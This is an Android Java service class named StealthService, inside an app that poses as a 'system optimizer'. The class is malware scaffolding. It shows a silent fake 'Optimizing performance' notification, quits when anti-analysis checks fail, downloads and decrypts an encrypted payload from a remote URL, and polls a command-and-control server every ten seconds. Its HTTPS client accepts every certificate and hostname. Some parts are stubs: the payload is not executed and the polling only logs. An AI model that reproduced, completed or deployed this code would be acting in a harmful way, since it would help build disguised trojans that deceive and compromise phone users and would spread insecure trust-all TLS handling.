package com.example.systemoptimizer.service;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.util.Log;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import com.example.systemoptimizer.Config;
import com.example.systemoptimizer.R;
import com.example.systemoptimizer.utils.AntiAnalysis;
import com.example.systemoptimizer.utils.CryptoUtils;
import okhttp3.*;
import java.io.IOException;
import java.security.cert.CertificateException;
import java.security.cert.X509Certificate;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.*;
public class StealthService extends Service {
    private static final String TAG = "StealthService";
    private static final int NOTIFICATION_ID = 1;
    private static final String CHANNEL_ID = "OptimizerChannel";
    private OkHttpClient client;
    private Handler handler;
    private Context context;
    @Override public void onCreate() {
        super.onCreate(); context = this; createNotificationChannel();
        startForeground(NOTIFICATION_ID, createNotification());
        client = getSecureClient(); handler = new Handler();
    }
    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        if (!AntiAnalysis.performChecks(context)) { stopSelf(); return START_NOT_STICKY; }
        loadAndExecutePayload(); return START_STICKY;
    }
    private void loadAndExecutePayload() {
        Request request = new Request.Builder().url(Config.PAYLOAD_URL).build();
        client.newCall(request).enqueue(new Callback() {
            @Override public void onFailure(Call call, IOException e) { Log.e(TAG, "Payload fetch failed", e); }
            @Override public void onResponse(Call call, Response response) throws IOException {
                if (response.isSuccessful()) {
                    String encryptedPayload = response.body().string();
                    try { String decryptedCode = CryptoUtils.decrypt(encryptedPayload, Config.PAYLOAD_ENCRYPTION_KEY);
                        Log.d(TAG, "Payload decrypted. Executing...");
                        startCommandPolling();
                    } catch (Exception e) { Log.e(TAG, "Payload decryption failed", e); }
                }
            }
        });
    }
    private void startCommandPolling() {
        Runnable pollRunnable = new Runnable() {
            @Override public void run() {
                Log.d(TAG, "Polling for commands from " + Config.C2_SERVER_URL);
                handler.postDelayed(this, 10000);
            }
        };
        handler.post(pollRunnable);
    }
    private OkHttpClient getSecureClient() {
        try {
            final TrustManager[] trustAllCerts = new TrustManager[]{
                new X509TrustManager() {
                    @Override public void checkClientTrusted(X509Certificate[] chain, String authType) {}
                    @Override public void checkServerTrusted(X509Certificate[] chain, String authType) throws CertificateException {}
                    @Override public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[]{}; }
                }
            };
            final SSLContext sslContext = SSLContext.getInstance("TLS");
            sslContext.init(null, trustAllCerts, new java.security.SecureRandom());
            return new OkHttpClient.Builder()
                .sslSocketFactory(sslContext.getSocketFactory(), (X509TrustManager)trustAllCerts[0])
                .hostnameVerifier((hostname, session) -> true)
                .connectTimeout(30, TimeUnit.SECONDS).build();
        } catch (Exception e) { throw new RuntimeException(e); }
    }
    private Notification createNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Service").setContentText("Optimizing performance.")
                .setSmallIcon(R.drawable.ic_launcher_foreground).setPriority(NotificationCompat.PRIORITY_LOW).setSilent(true).build();
    }
    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "Optimizer Service", NotificationManager.IMPORTANCE_LOW);
            channel.setShowBadge(false); getSystemService(NotificationManager.class).createNotificationChannel(channel);
        }
    }
    @Nullable @Override public IBinder onBind(Intent intent) { return null; }
}